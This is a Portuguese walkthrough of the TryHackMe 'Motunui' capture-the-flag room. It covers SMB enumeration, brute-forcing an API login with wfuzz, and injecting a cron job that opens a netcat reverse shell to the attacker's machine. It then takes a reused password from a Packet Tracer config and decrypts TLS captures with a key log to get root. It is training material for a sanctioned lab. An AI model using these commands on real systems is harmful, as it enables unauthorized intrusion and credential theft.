# Motunui - guia de resolução

Sala: [Motunui](https://tryhackme.com/room/motunui) · Tipo: Challenge · Dificuldade: Hard

Use a Kali local na VPN do TryHackMe e inicie somente a Lab Machine. A cadeia passa por SMB, uma captura de rede, uma API de tarefas agendadas e um arquivo do Cisco Packet Tracer. Substitua `<IP>` e `<KALI_IP>` pelos endereços da sua instância.

## 1. Descobrir a API pelos rastros de rede

```bash
nmap -Pn -sC -sV -p 22,80,139,445,3000,5000 <IP>
smbclient -L //<IP>/ -N
smbclient //<IP>/traces -N
```

No compartilhamento `traces`, entre no diretório `maui` e baixe `ticket_6746.pcapng`. Abra a captura no Wireshark. Há uma requisição HTTP a `/dashboard.png`; exporte o objeto e examine seus metadados/strings para identificar o virtual host de desenvolvimento. Acrescente ao `/etc/hosts` os nomes `d3v3lopm3nt.motunui.thm` e `api.motunui.thm`, ambos apontando para `<IP>`.

A rota `http://d3v3lopm3nt.motunui.thm/docs/` expõe a documentação da API. Leia `README.md` e as rotas `/v2/login` e `/v2/jobs`. A API usa a porta 3000. A rota antiga `/v1/login` dá a pista do usuário `maui`.

## 2. Autenticar e criar uma tarefa agendada

Teste o usuário `maui` com o dicionário comum, filtrando as respostas HTTP 401. O login bem sucedido retorna um `hash` para autorizar a chamada seguinte:

```bash
wfuzz -u http://api.motunui.thm:3000/v2/login \
  -w /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt \
  -H 'Content-Type: application/json' \
  -d '{"username":"maui","password":"FUZZ"}' --hc 401
```

Confirme a senha encontrada com `curl` e copie o `hash` retornado:

```bash
curl -s http://api.motunui.thm:3000/v2/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"maui","password":"<SENHA_ENCONTRADA>"}'
```

A rota `POST /v2/jobs` aceita uma linha de cron. Inicie `nc -lvnp 9001` na Kali e envie uma tarefa que devolva um shell quando o próximo minuto começar:

```bash
JOB='* * * * * rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <KALI_IP> 9001 > /tmp/f'
jq -n --arg h '<HASH_DA_API>' --arg j "$JOB" '{hash:$h,job:$j}' |
  curl -s http://api.motunui.thm:3000/v2/jobs \
    -H 'Content-Type: application/json' --data-binary @-
```

Confirme com `id`: o processo roda como `www-data`.

## 3. Identificar a senha de Moana e a flag de usuário

Examine `/home/moana/read_me`. O texto aponta para um projeto de rede. Encontre o arquivo com `find / -name '*.pkt' 2>/dev/null` e transfira `/etc/network.pkt` para a Kali por `scp` ou por uma conexão `nc` separada. No Cisco Packet Tracer, abra o projeto e, no CLI do switch, execute `en` e `show run`. Localize a senha de `moana`; a dica do arquivo informa que ela a reutiliza. Entre por SSH:

```bash
ssh moana@<IP>
cat /home/moana/user.txt
```

Resposta: `THM{m0a...}`

## 4. Recuperar a credencial de root pela captura TLS

A variável de ambiente `SSLKEYLOGFILE` aponta para `/etc/ssl.txt`, um arquivo de segredos de sessão TLS. Copie esse arquivo e `ticket_6746.pcapng` para a Kali. No Wireshark, configure **Preferences → Protocols → TLS → (Pre)-Master-Secret log filename** com o caminho de `ssl.txt`. A captura passa a mostrar o tráfego HTTPS descriptografado. Filtre requisições POST e procure a autenticação de root. Pela linha de comando, use:

```bash
tshark -r ticket_6746.pcapng \
  -o tls.keylog_file:"$(pwd)/ssl.txt" \
  -Y 'http.request.method == "POST"' -V |
  rg -i 'host:|uri:|user|password|root'
```

Use a credencial recuperada no serviço SSH e leia `/root/root.txt`. Os segredos TLS e a captura são artefatos da instância; elimine as cópias locais depois da análise.

Resposta: `THM{h34...}`

## Perguntas e respostas mascaradas

| # | Pergunta | Resposta mascarada |
| --- | --- | --- |
| 1 | What is the user flag? | `THM{m0a...}` |
| 2 | What is the root flag? | `THM{h34...}` |

## Arquivos auxiliares

Nenhum script auxiliar local é necessário; os comandos e os artefatos obtidos na instância cobrem a resolução.
